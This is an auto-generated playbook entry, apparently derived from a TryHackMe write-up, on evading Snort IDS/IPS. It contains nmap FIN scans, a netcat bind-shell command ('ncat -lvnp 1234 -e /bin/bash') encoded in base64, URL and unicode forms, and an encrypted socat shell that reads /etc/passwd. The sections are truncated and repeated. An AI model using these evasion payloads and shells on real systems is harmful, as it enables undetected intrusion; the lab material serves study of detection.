# Network Security Solutions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ECAFF5AED060F443`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Network Security Solutions.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Network%20Security%20Solutions.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

An Intrusion Detection System (IDS) is a system that detects network or system intrusions. One analogy that comes to mind is a guard watching live feeds from different security cameras. He can spot a theft, but he cannot stop it by himself. However, if this guard can contact another guard and ask them to stop the robber, detection turns into prevention. An Intrusion Detection and Prevention System (IDPS) or simply Intrusion Prevention System (IPS) is a system that can detect and prevent intrusions. Understanding the difference between detection and prevention is essential. Snort is a network intrusion detection and intrusion detection system. Consequently, Snort can be set up as an IDS or an

## Concept

An Intrusion Detection System (IDS) is a system that detects network or system intrusions. One analogy that comes to mind is a guard watching live feeds from different security cameras. He can spot a theft, but he cannot stop it by himself. However, if this guard can contact another guard and ask them to stop the robber, detection turns into prevention. An Intrusion Detection and Prevention System (IDPS) or simply Intrusion Prevention System (IPS) is a system that can detect and prevent intrusions. Understanding the difference between detection and prevention is essential. Snort is a network intrusion detection and intrusion detection system. Consequently, Snort can be set up as an IDS or an

## Objective

Reproduce the documented solution for Network Security Solutions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- IDS/IPS Rule Triggering
- Evasion via Protocol Manipulation
- Evasion via Payload Manipulation
- Evasion via Payload Manipulation (command 2)

## Tools

nmap, netcat, socat, file, wireshark, openssl, cyberchef

## Phases

### analysis: IDS/IPS Rule Triggering

Each IDS/IPS has a certain syntax to write its rules. For example, Snort uses the following format for its rules: Rule Header (Rule Options), where Rule Header constitutes: Action: Examples of action include alert, log, pass, drop, and reject. Protocol: TCP, UDP, ICMP, or IP. Source IP/Source Port: !{target_ip}/16 any refers to everything not in the class B subnet {target_ip}/16. Direction of Flow: -> indicates left (source) to right (destination), while <> indicates bi-directional traffic. Destinat

**Expected:** Snort Logs

           
[**] [1:1000031:1] Netcat Exploitation [**]
[Priority: 0] 
01/14-12:51:26.717401 {target_ip}:45480 -> {target_ip}:80
TCP TTL:63 TOS:0x0 ID:34278 IpLen:20 DgmLen:541 DF
***AP*** Seq: 0x26B5C2F  Ack: 0x0  Win: 0x0  TcpLen: 32

[**] [1:1000031:1] Netcat Exploitation [**]
[Priority: 0] 
01/14-12:51:26.717401 {target_ip}:45480 -> {target_ip}:80
TCP TTL:63 TOS:0x0 ID:34278 IpLen:20 DgmLen:541 DF
***AP*** Seq: 0x26B5C2F  Ack: 0xF1090882  Win: 0x3F  TcpLen: 32
TCP Options (3) => NOP NOP TS: 2244530364 287085341

### analysis: Evasion via Protocol Manipulation

Evading a signature-based IDS/IPS requires that you manipulate your traffic so that it does not match any IDS/IPS signatures. Here are four general approaches you might consider to evade IDS/IPS systems. Evasion via Protocol Manipulation Evasion via Payload Manipulation Evasion via Route Manipulation Evasion via Tactical Denial of Service (DoS) This room focuses on evasion using nmap and ncat/socat. The evasion techniques related to Nmap are discussed in great detail in the Firewalls room. This

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sF -Pn {target_ip}
[sudo] password for kali: 
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-11 11:20 EDT
Nmap scan report for {target_ip}
Host is up (0.19s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE         SERVICE
22/tcp   open|filtered ssh
8080/tcp open|filtered http-proxy

Nmap done: 1 IP address (1 host up) scanned in 9.40 seconds

### analysis: Evasion via Payload Manipulation

Evasion via payload manipulation includes: Obfuscating and encoding the payload Encrypting the communication channel Modifying the shellcode Obfuscate and Encode the Payload Because the IDS rules are very specific, you can make minor changes to avoid detection. The changes include adding extra bytes, obfuscating the attack data, and encrypting the communication. Consider the command ncat -lvnp 1234 -e /bin/bash, where ncat will listen on TCP port 1234 and connect any incoming connection to the B

Documented artifact:
pentester@TryHackMe$ cat input.txt
ncat -lvnp 1234 -e /bin/bash
$ base64 input.txt
bmNhdCAtbHZucCAxMjM0IC1lIC9iaW4vYmFzaA==

**Expected:** pentester@TryHackMe$ socat -d -d OPENSSL-LISTEN:4443,cert=thm-reverse.pem,verify=0,fork STDOUT
[...]
2022/02/24 15:54:28 socat[7620] N starting data transfer loop with FDs [7,7] and [1,1]

cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
[...]
...
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ nano input.txt           
                                                                                           
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ base64 input.txt                         
bmNhdCAtbHZucCAxMjM0IC1lIC9iaW4vYmFzaAo=
                                                                                           
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ openssl req -x509 -newkey rsa:4096 -days 365 -subj '/CN=www.redteam.thm/O=Red Team THM/C=UK' -nodes -keyout thm-reverse.key -out thm-reverse.crt
.....+...+...+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++*....+.+..+......+..........+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++*.+...............+.+.....+............+............+.........+......+....+...........+........................+.+...+......+.....+.+.........+.........+..+......+..........+............+...+...

### analysis: Evasion via Payload Manipulation (command 2)

Evasion via payload manipulation includes: Obfuscating and encoding the payload Encrypting the communication channel Modifying the shellcode Obfuscate and Encode the Payload Because the IDS rules are very specific, you can make minor changes to avoid detection. The changes include adding extra bytes, obfuscating the attack data, and encrypting the communication. Consider the command ncat -lvnp 1234 -e /bin/bash, where ncat will listen on TCP port 1234 and connect any incoming connection to the B

Documented artifact:
Pentester Terminal

           
pentester@TryHackMe$ urlencode ncat -lvnp 1234 -e /bin/bash
ncat%20-lvnp%201234%20-e%20%2Fbin%2Fbash

**Expected:** pentester@TryHackMe$ socat -d -d OPENSSL-LISTEN:4443,cert=thm-reverse.pem,verify=0,fork STDOUT
[...]
2022/02/24 15:54:28 socat[7620] N starting data transfer loop with FDs [7,7] and [1,1]

cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
[...]
...
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ nano input.txt           
                                                                                           
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ base64 input.txt                         
bmNhdCAtbHZucCAxMjM0IC1lIC9iaW4vYmFzaAo=
                                                                                           
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ openssl req -x509 -newkey rsa:4096 -days 365 -subj '/CN=www.redteam.thm/O=Red Team THM/C=UK' -nodes -keyout thm-reverse.key -out thm-reverse.crt
.....+...+...+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++*....+.+..+......+..........+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++*.+...............+.+.....+............+............+.........+......+....+...........+........................+.+...+......+.....+.+.........+.........+..+......+..........+............+...+...

### analysis: Evasion via Payload Manipulation (command 3)

Evasion via payload manipulation includes: Obfuscating and encoding the payload Encrypting the communication channel Modifying the shellcode Obfuscate and Encode the Payload Because the IDS rules are very specific, you can make minor changes to avoid detection. The changes include adding extra bytes, obfuscating the attack data, and encrypting the communication. Consider the command ncat -lvnp 1234 -e /bin/bash, where ncat will listen on TCP port 1234 and connect any incoming connection to the B

Documented artifact:
input 
ncat -lvnp 1234 -e /bin/bash

recipe: escape unicode characters

output

\u006E\u0063\u0061\u0074\u0020\u002D\u006C\u0076\u006E\u0070\u0020\u0031\u0032\u0033\u0034\u0020\u002D\u0065\u0020\u002F\u0062\u0069\u006E\u002F\u0062\u0061\u0073\u0068

**Expected:** pentester@TryHackMe$ socat -d -d OPENSSL-LISTEN:4443,cert=thm-reverse.pem,verify=0,fork STDOUT
[...]
2022/02/24 15:54:28 socat[7620] N starting data transfer loop with FDs [7,7] and [1,1]

cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
[...]
...
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ nano input.txt           
                                                                                           
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ base64 input.txt                         
bmNhdCAtbHZucCAxMjM0IC1lIC9iaW4vYmFzaAo=
                                                                                           
┌──(kali㉿kali)-[~/IDS_IPS_evasion]
└─$ openssl req -x509 -newkey rsa:4096 -days 365 -subj '/CN=www.redteam.thm/O=Red Team THM/C=UK' -nodes -keyout thm-reverse.key -out thm-reverse.crt
.....+...+...+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++*....+.+..+......+..........+++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++++*.+...............+.+.....+............+............+.........+......+....+...........+........................+.+...+......+.....+.+.........+.........+..+......+..........+............+...+...

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Network Security Solutions.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Network%20Security%20Solutions.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
